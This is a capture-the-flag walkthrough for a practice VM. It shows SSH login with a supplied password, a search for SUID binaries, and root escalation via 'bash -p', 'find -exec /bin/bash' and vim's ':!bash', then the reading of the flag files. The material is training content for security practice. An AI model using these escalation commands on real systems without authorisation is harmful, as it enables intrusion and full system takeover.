# Method 1: Direct SUID Binary Exploitation

## Overview
This method involves finding and exploiting SUID (Set User ID) binaries that run with elevated privileges. The VM contains multiple SUID binaries for practice.
- SSH access to machine
- Basic Linux command knowledge

## 🛠️ Steps

### Step 1: SSH Access
```bash
ssh nexus@<IP>
# Password: nexuspass123
```

### Step 2: Find SUID Binaries
```bash
find /home/nexus/bin -perm -u=s -type f
# Expected output:
# /home/nexus/bin/find
# /home/nexus/bin/nmap
# /home/nexus/bin/mount
# /home/nexus/bin/vim
# /home/nexus/bin/bash
# /home/nexus/bin/sh
```

### Step 3: Privilege Escalation

#### Method A: Bash SUID
```bash
/home/nexus/bin/bash -p
# Now you're root
```

#### Method B: Find SUID
```bash
/home/nexus/bin/find /etc/passwd -exec /bin/bash \;
# Now you're root
```

#### Method C: Vim SUID
```bash
/home/nexus/bin/vim
# In vim: :!bash
# Now you're root
```

### Step 4: Capture Flags
```bash
# User flag
cat /home/nexus/user.txt

# Root flag
cat /root/root.txt
```

## 📊 Success Rate
- **Difficulty**: Easy
- **Success Rate**: 95%
- **Time Required**: 5-10 minutes

## 💡 Tips
- SUID binaries are in `/home/nexus/bin`
- All SUID binaries are owned by root
- Bash SUID method is most reliable

## ⚠️ Notes
- This method bypasses all other challenges
- No need for web exploitation or steganography
- Fastest path to complete CTF
